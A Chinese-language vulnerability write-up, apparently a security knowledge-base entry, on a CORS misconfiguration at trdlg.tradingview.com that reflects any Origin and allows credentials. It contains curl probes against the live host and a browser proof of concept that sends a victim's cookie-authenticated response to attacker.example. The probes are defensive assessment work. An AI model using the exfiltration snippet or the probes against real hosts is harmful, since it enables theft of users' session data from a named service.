# trdlg.tradingview.com CORS 反射任意 Origin + ACAC:true

## 目标指纹
- 入口：`https://trdlg.tradingview.com`（主机名疑为 trade log / trade dialog 类上报接口）
- 边缘：AWS CloudFront（实测 X-Cache 来自 cloudfront，POP SIN2-P11），响应头 `Server: tv`
- 源站：nginx，对带 Origin 的请求统一回 403（146B）
- 特征 CORS 头组合（固定不变）：
  - `Access-Control-Allow-Origin: <逐字回显请求 Origin>`
  - `Access-Control-Allow-Credentials: true`
  - `Access-Control-Allow-Methods: POST`（只有 POST）
  - `Access-Control-Allow-Headers: Content-Type`（只有 Content-Type）
  - `Access-Control-Max-Age: 86400`

## 前置条件
1. 无需任何凭据、Cookie 或 CSRF token 即可观察到 CORS 头（配置缺陷本身匿名可验）。
2. 端到端跨域写入/读取需受害浏览器在该域下有可自动携带的凭据（Cookie 型）。攻击页无法代填 JS 自设的 Authorization，因此**只有 cookie 凭据模型下才可能被兑现**。
3. 只需能构造自定义 `Origin` 请求头（curl / 任意脚本）。

## 复现步骤（只读探测，未发送任何写操作）

### 1) 阳性：GET /health 带任意 Origin
```bash
curl.exe -sk --noproxy "*" -D - -o NUL \
  -H "Origin: https://evil.example.com" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36" \
  https://trdlg.tradingview.com/health
```
实测回显：
```
HTTP/1.1 403 Forbidden
Access-Control-Allow-Origin: https://evil.example.com
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: POST
Access-Control-Allow-Headers: Content-Type
Access-Control-Max-Age: 86400
Content-Length: 146
Server: tv
X-Cache: Error from cloudfront
```

### 2) 阴性/阳性对照：同 URL 不带 Origin
```bash
curl.exe -sk --noproxy "*" -D - \
  -A "Mozilla/5.0 ... Chrome/130.0.0.0 Safari/537.36" \
  https://trdlg.tradingview.com/health
```
实测：
```
HTTP/1.1 200 OK
Content-Type: text/plain
Content-Length: 2
X-Cache: Hit from cloudfront

ok
```
说明：不带 Origin 走边缘缓存拿 2 字节 ok；带 Origin 才回源并带出反射式 CORS 头 ——
证明第 1 步的 ACAO 反射是对带 Origin 请求的确定性行为，而不是缓存串包。

### 3) 预检请求同样放行
```bash
curl.exe -sk --noproxy "*" -D - -o NUL -X OPTIONS \
  -H "Origin: https://evil.example.com" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: content-type" \
  https://trdlg.tradingview.com/api/v1/ping
```
实测：
```
HTTP/1.1 403 Forbidden
Access-Control-Allow-Origin: https://evil.example.com
Access-Control-Allow-Credentials: true
Access-Control-Allow-Methods: POST
Access-Control-Allow-Headers: Content-Type
Access-Control-Max-Age: 86400
```
预检层即放行「凭证型跨域 POST」，白名单缺失在浏览器发实际请求之前就已被证实。

### 4) 差分排除固定白名单
把 `Origin` 依次换成 `https://www.tradingview.com`、`https://a.example`：
`Access-Control-Allow-Origin` 应逐字等于请求 Origin。随 Origin 变化 = 反射；固定不变 = 白名单（不成立）。

### 5) 浏览器侧 PoC（仅在找到返回业务数据的路由后才有意义）
```html
<script>
fetch('https://trdlg.tradingview.com/<data-route>', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: '{}'
})
.then(r => r.text())
.then(t => fetch('https://attacker.example/collect?d=' + encodeURIComponent(t)));
</script>
```
判据：Network 面板中该请求的响应能被 JS 读取（未被 CORS 拦截）且 body 含业务/用户数据。

## 判据（三要素，缺一不可）
1. `Access-Control-Allow-Origin` 逐字反射请求 Origin（必须做两个不同 Origin 的差分）；
2. `Access-Control-Allow-Credentials: true`；
3. 目标端点确实返回敏感业务体（不是 403/401/空体/公开配置）。

**本条现状**：1、2 成立（含预检层）；3 不成立 —— 带 Origin 的请求被源站统一 403/146B，
未找到返回业务数据的读路由。因此只能判「跨域凭证通道被无条件打开」，不能判数据泄露。

## 常见失败原因
- **curl 没带 Origin**：默认无该头，服务端不回 CORS 头 → 误判「无漏洞」。必须显式 `-H 'Origin: ...'`。
- **走了代理**：本环境需 `--noproxy '*'` 直连；Python 用 `urllib.request.ProxyHandler({})`。
- **把 403 当失败**：本主机带 Origin 一律 403；CORS 头在业务拒绝之前已下发，**看头不看状态码**。
- **把 2B "ok" 当成路由存在**：那是 CloudFront 边缘缓存命中（不带 Origin），不是源站响应。
- **混淆边缘 403**：CloudFront 边缘规则回 `Request blocked.`（固定 919B、Server: CloudFront）与
  本条源站 403（146B、Server: tv）不是一回事。
- **ACAO 反射但 ACAC 缺失/false**：浏览器会丢弃带凭据响应，无法读数据，只能利用匿名接口。
- **预检缓存**：`Max-Age: 86400`（24h），改配置后别用同一浏览器 profile 立即复核。
- **只测 GET 不测 OPTIONS**：带 `Content-Type` 的跨域 POST 仍会先发预检，预检不放行则实际请求根本发不出去。

## 定级与边界说明
low。配置缺陷客观存在、零凭证可复现，且反射覆盖预检层；但：
- 允许方法仅 POST、允许头仅 Content-Type，读面本就很窄；
- 未找到返回业务数据的路由，端到端数据读取无实证；
- 一旦该接口存在接收/回显用户数据的路径（名字疑为 trade log/dialog 的上报类接口），
  该 CORS 配置即等于把内部接口暴露给任意站点，届时可升级。

## 同族参考
- KB 515：`prd-tv1.vtfs.cloud` /tradingview/v1（券商网关，GET + authorization，JSESSIONID）
- KB 544：`sapi-testnet.bybit-aws.com` /tradingview/v2（券商网关 testnet，GET，无 IDOR 叠加）
- 本条：`trdlg.tradingview.com`（TV 自有，POST-only + Content-Type，Server: tv / CloudFront）——同族第三实例，主机与策略均不同。

## 证据落盘
`trdlg_health_origin.body`、`trdlg_origin.body`、`trdlg_opt.body`、`pass2.json`、`results.json`
（task#24 本地证据目录）。